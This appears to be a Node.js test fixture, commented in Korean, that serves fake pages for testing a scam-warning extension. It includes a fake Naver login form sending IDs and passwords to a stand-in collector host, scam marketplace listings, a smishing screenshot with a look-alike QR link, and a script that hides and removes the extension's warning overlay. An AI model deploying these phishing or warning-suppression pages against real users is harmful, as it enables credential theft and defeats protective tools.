/** 시험용 화면(가짜 로그인, 중고거래 글, 캡처)과 그 화면을 보여 주는 서버 */
import { createReadStream, existsSync, statSync } from 'node:fs';
import { createServer } from 'node:http';
import { join } from 'node:path';
import { PAGE_PORT, SPEECH_MODELS } from './common.mjs';

// 중고거래 게시글처럼 생긴 페이지 (중고나라·당근처럼 schema.org 상품 정보를 넣음)
// 평범한 판매 글인데 AI 모델만 의심함. 번개장터처럼 상품 정보가 없고 글이 버튼보다 늦게 나옴
export const LATE_LISTING = `<!doctype html><html lang="ko"><body><main>오늘의 추천 아이템 새 신발 5,000원 택배만 가능해요 카톡 아이디 sell0912 로 연락주세요</main><script>setTimeout(() => {
  document.querySelector('main').innerText = '미개봉 캐릭터 뱃지 일괄 78,000원 미개봉이라 개봉 후 알 수 있는 하자로 환불은 불가합니다 문의 없으실 경우 바로 안전결제 해주세요! 구매하기';
}, 4000)</script></body></html>`;
export const LISTING = `<!doctype html><html lang="ko"><head>
<script type="application/ld+json">${JSON.stringify({
  '@context': 'https://schema.org',
  '@type': 'Product',
  name: '아이폰 16 프로 미개봉 급처',
  description: '지방이라 택배만 가능해요 입금하시면 오늘 바로 발송합니다 카톡 아이디 sell0912 로 연락주세요',
  offers: { '@type': 'Offer', price: '600000.0', priceCurrency: 'KRW' },
})}</script>
</head><body><main><h1>아이폰 16 프로 미개봉 급처</h1>
<p>지방이라 택배만 가능해요 입금하시면 오늘 바로 발송합니다 카톡 아이디 sell0912 로 연락주세요</p></main></body></html>`;

// 해킹된 꽃집 사이트에 심은 가짜 네이버 로그인 화면. 로그인 칸은 1초 뒤에 그림 (늦게 그리는 사이트 흉내)
export const FAKE_LOGIN = `<!doctype html><html lang="ko"><head><title>네이버 : 로그인</title></head><body><script>
setTimeout(() => { document.body.innerHTML = '<form action="https://collect.example.top/x"><input name="id"><input type="password"></form>'; }, 1000);
</script></body></html>`;

/** 압축하지 않은 ZIP. 앱 설치 파일 흉내에 씀 */
export function zip(name, data) {
  const local = Buffer.alloc(30);
  local.writeUInt32LE(0x04034b50, 0);
  local.writeUInt32LE(data.length, 18);
  local.writeUInt32LE(data.length, 22);
  local.writeUInt16LE(name.length, 26);
  const dir = Buffer.alloc(46);
  dir.writeUInt32LE(0x02014b50, 0);
  dir.writeUInt32LE(data.length, 20);
  dir.writeUInt32LE(data.length, 24);
  dir.writeUInt16LE(name.length, 28);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(1, 10);
  end.writeUInt32LE(dir.length + name.length, 12);
  end.writeUInt32LE(local.length + name.length + data.length, 16);
  return Buffer.concat([local, Buffer.from(name), data, dir, Buffer.from(name), end]);
}

// 사진 검사용 '캡처': 문자 화면과 QR(https://naevr-login.localhost/, lib/ocr-text.test.ts와 같은 그림)
export const QR_ROWS =
  '1fcfe7f 1046b41 175025d 174b65d 174ee5d 1047741 1fd557f 10900 1df0fc4 1f091c1 8c4947 131db12 1fe7bcb a0d1c9 10f50e7 ea2b12 1553bf8 1131b 1fd9b5b 105bf1b 175f9fa 1745b3c 1750d91 1056d1a 1fd5b23'.split(' ');
export const qrRects = (rows) => rows.flatMap((row, r) =>
  [...parseInt(row, 16).toString(2).padStart(rows.length, '0')].map((b, c) => (b === '1' ? `<rect x="${c}" y="${r}" width="1" height="1"/>` : '')),
).join('');
export const QR_RECTS = qrRects(QR_ROWS);
// 진짜 주소의 QR: https://naver.com
export const REAL_QR =
  '1fc87f 104441 175e5d 174e5d 17485d 104041 1fd57f 1b00 1df6c4 15b371 56d97 143312 ef528 1173 1fdb17 105830 175f09 174b98 175bd5 105f12 1fd39b'.split(' ');
export const CAPTURE = `<!doctype html><html lang="ko"><body style="margin:0;padding:24px;background:#b2c7d9;font:17px 'Malgun Gothic','Noto Sans CJK KR',sans-serif">
<div style="background:#fff;border-radius:10px;padding:12px;width:340px;line-height:1.5">[경찰청] 교통법규 위반 벌금 미납 고지 확인 https://police-fine.top 문의 010-1234-5678</div>
<svg width="198" height="198" viewBox="-4 -4 33 33" shape-rendering="crispEdges" style="background:#fff;margin-top:24px;display:block">${QR_RECTS}</svg></body></html>`;

// 경고창을 방해하는 페이지: 화면을 덮는 창을 띄우고, 경고창을 숨기고, 화면을 다시 그리듯 한 번 지우고, 새 창으로 또 덮음
export const HOSTILE = `<style>#scam-shield-root { display: none !important }</style>
<dialog id="ad" style="width:100vw;height:100vh;max-width:none;max-height:none">이벤트 당첨! 지금 로그인하세요</dialog>
<script>
  document.getElementById('ad').showModal();
  const wipe = setInterval(() => {
    const w = document.getElementById('scam-shield-root');
    if (w) { clearInterval(wipe); setTimeout(() => w.remove(), 300); setTimeout(cover, 1300); }
  }, 50);
  const cover = () => {
    const late = document.body.appendChild(document.getElementById('ad').cloneNode(false));
    late.removeAttribute('open'); late.textContent = '한 번 더!';
    late.showModal();
  };
</script>`;

export const page = createServer((req, res) => {
  if (req.url?.startsWith('/onnx-community/')) {
    const file = SPEECH_MODELS && join(SPEECH_MODELS, req.url.split('?')[0].replace(/\/resolve\/[0-9a-f]+\//, '/'));
    const found = file && existsSync(file);
    res.writeHead(found ? 200 : 404, { 'Access-Control-Allow-Origin': '*', ...(found && { 'Content-Length': statSync(file).size }) });
    return found ? createReadStream(file).pipe(res) : res.end();
  }
  // 메일 사이트처럼 틀로 나뉘거나(frames) 보안 정책이 엄격한 페이지
  if (req.url?.startsWith('/strict')) {
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy': "default-src 'none'; style-src 'none'; frame-src 'self'; require-trusted-types-for 'script'; trusted-types 'none'",
    });
    return res.end(
      req.url === '/strict/frames'
        ? '<!doctype html><html><head><title>메일</title></head><frameset cols="30%,70%"><frame src="/strict/a"><frame src="/strict/b"></frameset></html>'
        : '<!doctype html><html lang="ko"><body><p>엄마 나 폰 고장났어</p></body></html>',
    );
  }
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  if (req.url?.startsWith('/capture')) return res.end(CAPTURE);
  if (req.url === '/products/3') return res.end(LATE_LISTING);
  if (req.url?.startsWith('/products/')) return res.end(LISTING);
  if (req.url?.startsWith('/files/')) return res.end(FAKE_LOGIN + (req.url.includes('hostile') ? HOSTILE : ''));
  if (req.url?.startsWith('/hostile')) return res.end(`<!doctype html><html lang="ko"><body><h2>로그인</h2>${HOSTILE}</body></html>`);
  if (req.url?.startsWith('/copied/')) {
    const links = Array.from({ length: 12 }, (_, i) => `<a href="https://www.kbstar.com/m${i}">메뉴</a>`).join('');
    return res.end(`<!doctype html><html lang="ko"><head><title>로그인</title></head><body>${links}<form><input type="password"></form></body></html>`);
  }
  if (req.url?.startsWith('/member/')) return res.end(FAKE_LOGIN.replace('네이버 : 로그인', '우리동네 꽃집 - 로그인'));
  res.end('<!doctype html><html lang="ko"><body><h2>로그인</h2><input placeholder="아이디"></body></html>');
}).listen(PAGE_PORT, '127.0.0.1');
